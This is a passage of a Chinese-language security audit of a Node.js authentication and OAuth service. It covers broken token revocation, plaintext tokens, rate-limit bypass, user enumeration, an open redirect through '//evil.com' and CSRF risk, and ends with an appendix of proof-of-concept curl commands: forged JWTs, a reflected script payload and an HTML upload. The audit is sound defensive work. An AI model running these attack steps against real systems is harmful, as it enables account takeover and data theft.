**影响**：用户/管理员点"撤销"后会得到 `success:true`，实际 token 仍有效最长 7 天；三个入口互相矛盾，事后无法回答"到底撤了什么"。**最小修复**：给 `Session` 加 `client_id`，`revoke` 落 `revoked_tokens`（或 Redis 黑名单）并在 `verifyOAuthAccessToken` 里查一次；`revoke-app` 只删该 client 的会话行。**为什么单文件漏**：oauth.md 已分别记录"空实现"和"多删会话"，但没有把它们归并为"撤销语义不可证"，也没有指出 `jti` 死字段使"撤销"在数据模型上无处落地（缺 `client_id` 关联）。

### [S2-02] "选哪套存储"等于"选哪档安全等级"：JSON 分支的读-改-写无锁 + 明文令牌落盘

**评级：S2 中危 ｜ 可利用性：需前置条件（并发窗口 / 一次文件读取权限）**

- `models-json/db.js:35-40` — 写盘是 `readFileSync`→`JSON.stringify`→`writeFileSync` 整文件覆盖（无锁、无原子性、无版本号）；`46-50` 的 `getNextId` 亦是读后算
- `models-json/AuthorizationCode.js:48-91` — `consume` 是读-改-写：并发下两次消费可都读到 `used:false` → **一码双花**（`oauth-api.md` S1-03 标"待验证"）
- `data/sessions.json:5-6,19-20,33-34` — **管理员与测试用户的 `session_token` + `refresh_token` 明文**；`data/users.json:7` 管理员 `password_hash` 为 `{}`
- 对照：`models/Session.js:6-11`（MySQL 参数化 + 事务语义）、`models-sqlite/Session.js:6-11`（预编译语句）

**影响**：同一份业务代码在三套存储下的并发/唯一性保证完全不同；`data/*.json` 任意一次备份、误上传、目录穿越、读权限泄露都等于**免密接管**（令牌明文），而 S1-02 的"刷新不轮换"让被泄露的 `refresh_token` 长期有效。**最小修复**：JSON 分支加单写锁（进程内 `mutex` + `fs.open` 的 `wx` 排他写），或干脆只保留 MySQL/SQLite 一套；`data/` 令牌改为存 SHA-256 摘要，`refresh_expires_at` 加绝对上限。**为什么单文件漏**：t2 在审 `db.js` 时只能写"无锁"，审 `data/*.json` 时只能写"含真实凭据"；只有叠加 S1-02（不轮换）才能得出"泄露一次 = 长期失陷"。

### [S2-03] 部署入口二义性：DEPLOYMENT.md 指向的是**最弱**的那一套（零限流、零 CAPTCHA、密码≥6）

**评级：S2 中危 ｜ 可利用性：需前置条件（按文档部署）**

`DEPLOYMENT.md:196`（`pm2 start server.js`）与 `:210`（`proxy_pass http://127.0.0.1:3000`）指向 `server.js` → `routes/auth.js`：无 helmet（`server.js:12-25`）、**零限流**、**零 CAPTCHA**、密码下限 6 位（`routes/auth.js:64-65`）、`json()` 无体积上限（`server.js:20`）；而 `admin`/`oauth`/`clients` 只挂在 `server-json.js`（8001）。按文档部署 = 主入口无任何防撞库；按 `package.json:7`（`npm start` → `server-frontend.js` → 代理 8001）部署 = 后台可用但代理链毁掉 IP（S1-04）。**最小修复**：删掉 MySQL/SQLite 两套入口（见 §3），DEPLOYMENT.md 只描述一种拓扑；若保留，把 `apiLimiter/loginLimiter/captchaMiddleware` 挂到 `routes/auth.js` 与 `routes-sqlite/auth.js` 并加 helmet。**为什么单文件漏**：core.md S1-08 已说"三套装配不对齐"，routes-mysql.md S1-01 已说"两份路由零限流"；但没人指出**官方部署文档正指向那套零防护的入口**——这是可利用性判断的关键一步。

### [S2-04] 依赖与已知漏洞：`npm audit` 在本机不可用（有证据），已锁版本中无法核实的 4 个包需人工确认

**评级：S2 中危 ｜ 可利用性：理论风险（需逐个查证）**

**证据（本机 registry 镜像未实现审计端点）**
```
$ npm audit --omit=dev     # 在 %TEMP% 的 package.json+lock 副本上执行，未触碰项目文件
npm warn audit 404 Not Found - POST https://registry.npmmirror.com/-/npm/v1/security/advisories/bulk
{ error: '[NOT_IMPLEMENTED] /-/npm/v1/security/* not implemented yet' }
```

已锁版本（从 `package-lock.json` 提取）：

| 包 | 版本 | 判断 |
|---|---|---|
| express | 4.22.2 | 已高于 CVE-2024-29041（开放重定向，4.19.2 修）等 4.x 公告的修复线 |
| body-parser | 1.20.5 | 已高于 CVE-2024-45590 修复线 |
| path-to-regexp | 0.1.13 | 已高于 CVE-2024-45296（ReDoS）修复线 |
| qs / send / serve-static / cookie | 6.15.2 / 0.19.2 / 1.16.3 / 0.7.2 | 均在高危公告修复线之上 |
| multer | 2.2.0 | 已高于 CVE-2025-47935 / CVE-2025-47944（2.0.1 修） |
| jsonwebtoken / jws | 9.0.3 / 4.0.1 | 拒绝 `alg:none`、无已知可利用公告 |
| **bcryptjs** | **2.4.3** | 2.x 线仍在用（3.x 已发布）：**待验证**，建议随 3.x 升级 |
| **nodemailer** | **6.10.1** | 6.x 线末端：**待验证** |
| **http-proxy-middleware** | **3.0.7** | **待验证** |
| **express-rate-limit** | **8.6.1** | **待验证**；另见下 |

**另外两条依赖级事实（已实测）**：① `express-rate-limit` v8 在 `trust proxy=false` + 有 XFF 时，**每个请求都打印一条 `ValidationError` 栈**到 stderr（S1-04 证据）→ 日志污染/磁盘增长；② v8 的配置键是 `limit`，代码里用的 `max`（`middleware/security.js:9,20,32,42`）仍生效但已属兼容路径（core.md S2-08）。

**最小修复方向**：改用公共 registry 跑一次 `npm audit --production`（或启用 Dependabot），把上表 4 个"待验证"包逐个确认；同时按 S1-04 修好 trust proxy 以消掉每请求栈打印。

### [S2-05] 用户枚举 + 锁定的武器化：唯一的两道防线（CAPTCHA、IP 限流）一条可脚本求解、一条已被 S1-04 打穿

**评级：S2 中危 ｜ 可利用性：可直接利用（枚举）；锁定武器化需已知账号**

- `utils/captcha.js:28-57` — 题目与 `captchaId` **一起下发**（`GET /api/auth/captcha`），答案可程序计算；`security.js:52-69` 只要求"答对" → 对脚本零成本（core.md S2-05 同结论）
- `routes-json/auth.js:266-276,239-253,226-236` — 失败响应区分"剩余次数 N 次"（账号存在）/"账号或密码错误"（不存在）/"请 N 分钟后再试"（锁定）/"已被封禁" → **三重枚举 oracle**（`routes-json-auth.md` S2-1）
- `routes-json/auth.js:385-390` — 验证码登录用"新用户请输入昵称" vs 直接登录 → 邮箱存在性 oracle
- `models-json/User.js:87-104` — 5 次失败锁 15 分钟（按账号）→ 对已知账号每 15 分钟发 5 个请求即可**永久锁死**该账号（可用性武器化）

**最小修复**：`captcha.js` 删除（它不提供任何机器人防护，见 §3），改用邮箱验证码 + 双维度限流；`login` 失败响应统一文案与状态码（去掉剩余次数）；锁定改为"递增延迟 + 按 IP/账号双桶"而非硬锁。

### [S3-01] 审计日志既是取证工具又是数据泄露面
`data/user_logs.json` 明文存 `email`/`account`/`ip`/`ua`（26 条真实记录）；`server-json.js:67-74` 每请求 `console.log` 含 `req.originalUrl`（OAuth `code`、`state` 出现在查询串里）→ 日志文件即"授权码 + PII"的二次副本，且无轮转（core.md S2-06 已记录无轮转，此处补"含 code"这一点）。

### [S3-02] 登录后开放重定向（`//evil.com`）
`public/login.html:315-325` 的 `redirect.startsWith('/')` 放过协议相对 URL；与 `routes-json/oauth.js:73` 的 `/login?redirect=<originalUrl>` 拼接形成钓鱼链（ui.md S1-03 已记录前端侧，此处补"后端是这条 URL 的生成方"）。

### [S3-03] 一旦按 Capacitor 需要把 `COOKIE_SAME_SITE` 设为 `none`，全站写端点立刻可 CSRF
`server-json.js:40-57` 的默认 CORS 白名单硬编码 `https://localhost`（Capacitor 安卓 WebView 源）且 `credentials:true`；`routes-json/auth.js:71-75` 的 `sameSite` 完全由环境变量决定，`.env.example:31` 只给 `lax`。若要支持该客户端就必须 `none`，而**全站没有任何 CSRF token**（`middleware/security.js` 无此中间件，`oauth.js:412-425` 的授权表单也没有）→ 届时 `POST /api/admin/users/:id/reset-password`、`POST /api/clients/:id/regenerate`、`POST /api/oauth/authorize` 全部可被跨站提交。**评级 S3（依赖配置）但修复成本极低**：给写端点加 `Origin`/`Referer` 校验（一处中间件覆盖全部）。

---

## 2 假设排查（已核查、**不成立**的怀疑）

复审的价值一半在于排除。以下 8 条我按"跨文件组合"推演过，结论是不成立（或有明确边界）：

| 假设 | 结论 | 依据 |
|---|---|---|
| CORS 反射（回显任意 Origin） | **不成立** | `server-json.js:46-57` 是严格白名单 `allowed.includes(origin)`；不匹配时 `cb(new Error())`（后果是 500 + 无 CORS 头，见 core.md S2-07），**不回显** |
| 跨站读取（CORS + credentials 直接读响应） | **当前不成立** | `SameSite=lax`（`.env:9`）+ 严格白名单；仅在 S3-03 的 `none` 场景下才成立 |
| SMTP 头注入 | **不成立** | `routes-json/auth.js:307` 先 `isEmail().normalizeEmail()`；`utils/email.js:59-75` 仅拼接经过校验的地址与 6 位数字；nodemailer 6.x 亦拒绝 CRLF |
| `redirect_uri` 前缀绕过（`evil.com.attacker.com`） | **不成立**（精确匹配部分） | `models-json/Client.js:61` 先精确匹配；`/*` 分支用 `startsWith(prefix + '/')`，不能跨域。真正的风险是**合法的 4 条通配项**（S1-01） |
| SQL 注入 | **不成立** | `models/Session.js:6-11`、`models-sqlite/Session.js:6-11`、`config/database.js:4-13` 全参数化/预编译；`models-json/*` 是文件存储无 SQL |
| 6 位邮箱验证码可暴力枚举 | **不成立**（当前） | `models-json/EmailVerification.js:66-70` 5 次即作废 + `loginLimiter`；`hashVerificationCode` + `timingSafeEqual` 也在位 |
| `alg:none` / 算法混淆伪造 JWT | **不成立** | jsonwebtoken 9 要求密钥，`alg:none` 被拒（S0-01 的伪造走的是**真的** HS256 + 泄漏密钥，不是算法缺陷） |
| bcrypt 时序/哈希强度 | **不成立** | `utils/crypto.js:4` cost=12；`verifyPassword` 对非 `$2` 前缀直接 false（这也正好挡住 `data/users.json:7` 的 `{}`，失败即安全） |

---

## 3 过度设计（跨文件视角，可按此直接删）

| 标签 | 该删什么 | 替代 | 预计可删 |
|---|---|---|---|
| `delete` | `models/`、`models-json/`、`models-sqlite/` 三套存储 + 4 个入口（`server*.js`）并存 | 只保留一套存储 + 一个入口 | ~1100 行，且**一次性消掉** S1-02/S2-02/S2-03 三条链路的成因（语义漂移） |
| `delete` | `utils/jwt.js:11-25` 的 `generateAccessToken/generateRefreshToken/verifyToken` + `middleware/auth.js:1` 的死 import | 直接删 | ~18 行，并消灭"JWT 双令牌已实现"的错觉（S0-01 的认知成因） |
| `delete` | `utils/captcha.js` 全文件 + `security.js:52-69` 的 `captchaMiddleware` + 前端两处取题逻辑 | 邮箱验证码 + 双维度限流 | ~87 行 + 前端 ~40 行；**它挡不住任何脚本**，删掉只减攻击面与错误安全感 |
| `delete` | `utils/image-to-base64.js` | 邮件模板里用公开 URL 或内联常量 | 17 行 + 每封邮件省一次同步读盘 |
| `shrink` | `middleware/security.js:7-46` 四段限流样板 | 一个 `makeLimiter(win, limit, msg)` 工厂 | ~25 行 |
| `yagni` | `routes-json/oauth.js:291-295` 的假 `revoke` | 要么真实现（+黑名单），要么删掉端点 | 5 行；留着 = 骗用户以为已撤销 |
| `shrink` | `server*.js` 各自重写 cookie/CORS/静态/错误处理 | 一个 `createApp(storage)` | ~120 行 |

## 4 一致性/缺口：三套实现的安全语义矩阵（本报告的核心交付物）

| 安全属性 | MySQL (`server.js`+`routes/auth.js`) | SQLite (`server-sqlite.js`+`routes-sqlite/`) | JSON (`server-json.js`+`routes-json/`) | 后果 |
|---|---|---|---|---|
| 限流 | **无** | **无** | 有（但桶被 S1-04 打穿） | S2-03：文档指向最弱入口 |
| CAPTCHA | 无（且前端硬调 `/captcha` → 404） | 无 | 有（可脚本求解） | ui.md S2-10 |
| 密码下限 | 6 位、无复杂度 | 6 位、无复杂度 | 8 位 + 字母数字 | routes-mysql.md S2-09 |
| 会话令牌形式 | 不透明随机（JWT 为死代码） | 同 | 同 | 与文档"JWT 双令牌"不符 |
| 封禁生效点 | 登录 + 中间件 + refresh（**正确**） | 登录 + 中间件（**正确**） | **仅登录**（S1-02） | 封禁在 JSON 分支失效 |
| refresh 轮换 | **轮换**（`routes/auth.js:360-373`） | 轮换 | **不轮换 + 重算 30d**（S1-02） | 长期失陷 |
| refresh 过期校验 | 无（routes-mysql.md S1-04） | 有 | 有（但可重算） | 各处不同 |
| admin / oauth / clients | 无 | 无 | 有 | 能力只存在于一套实现里 |
| 身份用途 | `Authorization: Bearer` 也当会话（`middleware/auth.js:6`） | 仅 cookie | 仅 cookie | 令牌可经代理/日志流转 |

**建议**：合并为一套存储 + 一套路由 + 一套中间件；`auth-json.js` 与 `auth.js` 合并（取 `auth.js` 的 status 校验 + `auth-json.js` 的简洁），`Session` 统一取 MySQL 的"轮换 + 绝对过期"语义。

## 5 凭据与数据泄露（脱敏描述，不抄录值）

| 位置 | 内容类型 | 风险 |
|---|---|---|
| `.env:14` | SMTP 发信授权码（QQ 邮箱，16 位，**格式真实、非占位**） | 可直接以官方身份发钓鱼信；泄露 SPF/信誉 |
| `.env:21` | MySQL `root` 口令（**真实值**） | 若 3306 可达即整库沦陷 |
| `.env:10` | 管理员账号（真实 QQ 邮箱） | 与 S1-05 的账号名劫持/枚举配合 |
| `.env:15` | JWT 密钥 = 公开占位值 | **S0-01 的直接成因** |
| `data/sessions.json` | 3 条明文 `session_token`/`refresh_token`（含管理员，当前已过期但结构如此） | 一次备份/读泄露 = 免密接管；配合 S1-02 长期有效 |
| `data/users.json:7` | 管理员 `password_hash` 为 `{}` | 管理员**无法**用密码登录（只有邮箱验证码一条路）；同时说明该账号历史数据已损坏，`bcrypt.compare` 类异常路径值得注意 |
| `data/users.json:21` | 真实 bcrypt hash（`$2a$12$…`） | 离线爆破成本高，但可关联撞库 |

`.gitignore:2,5,7,10-12` 已把 `.env`、`data/*.json`、`public/uploads/` 排除在版本库外（`git ls-files` 实测只跟踪 `.env.example`），**所以泄露面是"部署目录/备份/压缩包/误提交 tar"，不是 git 历史**。建议：`.env` 迁到进程环境变量或密钥管理；`data/` 令牌改存摘要；部署脚本显式排除 `.env`、`data/`、`*.log`。

## 6 逐文件备注（只写它在链路里的角色，≤3 行/文件）

- **middleware/auth-json.js**：会话校验缺 status（S1-02 的支点）；被 `admin-auth.js` 复用，所以一个缺失同时废掉"封禁"和"管理员封禁"。
- **middleware/auth.js**：唯一校验 status 的中间件（正确），但把 `Authorization: Bearer` 当会话令牌；`verifyToken` 死 import 制造"JWT 已接入"的错觉。
- **middleware/admin-auth.js**：管理员 = 环境变量账号白名单（S1-05），注释示例是这套设计的说明书式漏洞。
- **middleware/security.js**：4 个限流器看着齐全，全部键在 `req.ip` 上 → 被 S1-04 一次性废掉；无 CSRF。
- **utils/jwt.js**：两个密钥字面值之一（S0-01）；`generate*` 三函数死代码；唯一活的路径是可伪造的 OAuth 验签。
- **utils/captcha.js**：题目答案同发，零机器人防护；是 S2-05 的"假防线"。
- **utils/crypto.js**：原语正确（cost 12、randomInt、SHA-256 + timingSafeEqual），是三条链路里唯一没问题的工具文件。
- **utils/email.js / image-to-base64.js**：无注入面；每次发信同步读盘（可删）。
- **routes/auth.js**：MySQL 分支——安全装配最弱，但 refresh/status 语义最正确；是判定 S1-02 为"缺陷"而非"设计"的对照物。
- **routes-json/auth.js**：三条 S1 的宿主（上传扩展名、refresh 语义、免密 code 兑换）+ 邮箱不唯一；也是唯一有 CAPTCHA 的分支。
- **routes-json/oauth.js**：S0-02 的两个反射 sink；scope 不白名单；`revoke` 空实现。
- **routes-json/admin.js**：所有"高价值动作"（封禁/重置密码/删用户/吊销会话）都在这里，S0-02 的利用终点。
- **routes-json/clients.js**：无属主字段使"重置 secret"变成任意用户越权（oauth.md S0-02 根因），并让 S1-01 的通配回调可自助申请。
- **server-json.js**：显式关闭 CSP（S0-02 的放大器）；trust proxy 默认关闭（S1-04）。
- **server-frontend.js**：用自己的 peer IP 覆盖 XFF（S1-04 真凶）；静态托管上传目录（S1-03 的 exploit 端点）；零安全头。
- **server.js / server-sqlite.js**：安全装配最弱的两套入口，DEPLOYMENT.md 指向前者（S2-03）。
- **.env / .env.example**：S0-01 的密钥来源；凭据泄露面（§5）。
- **data/*.json**：明文令牌与 PII；管理员记录 `password_hash` 损坏。
- **package-lock.json**：版本整体在线；4 个包待人工核实（S2-04）。

## 7 复现与验证附录

**环境与方法**：所有动态验证都在隔离实例上做（`PORT=18099`、`DATA_DIR=%TEMP%\az-exp-data`、`FRONTEND_PORT=18098`），脚本放在 `%TEMP%`，**未修改任何源码、未改动项目 `data/`、未触碰 `test/test-data/`（该目录正被其他审计员的测试写入）**。唯一产生的文件副作用是一个测试上传文件，已按精确路径校验后删除，`public/uploads/avatars/` 恢复为空（该目录被 `.gitignore:7` 忽略）。

| 编号 | 验证 | 命令/脚本 | 结果 |
|---|---|---|---|
| S0-01 | 伪造 token 被项目自身验签器接受 | `%TEMP%\az-jwt-proof.js` → `require('…/utils/jwt.js').verifyOAuthAccessToken(forge(secret))` | 两个公开占位密钥**分别**在"有 `.env`/无 `.env`"两种情况下各中一枚，均 `ACCEPTED`，scope 含 `admin` |
| S0-01 | 未认证取任意用户 PII | `curl -H "Authorization: Bearer <伪造>" /api/oauth/userinfo` | `HTTP 200` + `email/phone/status` |
| S0-02 | 未认证反射型 XSS | `curl "/api/oauth/authorize?response_type=code&client_id=<script>…&redirect_uri=http://x"` | `404` + 响应体含**原始** `<script>`；**无 CSP 响应头** |
| S1-03 | 任意扩展名上传并被以 HTML 返回 | `curl -F "avatar=@x.html;filename=x.html;type=image/png"` → `curl -i <前端域>/uploads/avatars/…html` | 上传 `success:true`；静态服务 `HTTP 200`，`Content-Type: text/html; charset=UTF-8` |
| S1-04 | 限流桶共享 | 11 次 `POST /api/auth/login`，各带不同 `X-Forwarded-For` | #1–#10 → `400`；**#11 → `429`**；stderr 出现 `ERR_ERL_UNEXPECTED_X_FORWARDED_FOR` |
| S2-04 | 依赖审计端点不可用 | `npm audit --omit=dev`（在 lock 副本上） | `404 … security/advisories/bulk`，`[NOT_IMPLEMENTED]` |

**未做动态验证（标注依据为代码阅读）**：`Client` 越权重置 secret（需先有会话 + 真实 client，静态证据已充分：`Client` 无 owner 字段、`clients.js:92-152` 无属主校验）；邮箱预占劫持（需真实邮箱收码，代码路径确定：`auth.js:156` 只查 account、`User.js:21-25` 取首条）；`SameSite=none` 下的 CSRF（依赖部署配置，无法在此环境证实）。

---
*本报告只做跨文件链路与可利用性判定，逐文件问题清单见 `audit/core.md`、`audit/oauth-api.md`、`audit/routes-json-auth.md`、`audit/routes-mysql.md`、`audit/ui.md`、`audit/models.md`；本文编号与它们不重叠，可并行合并。*
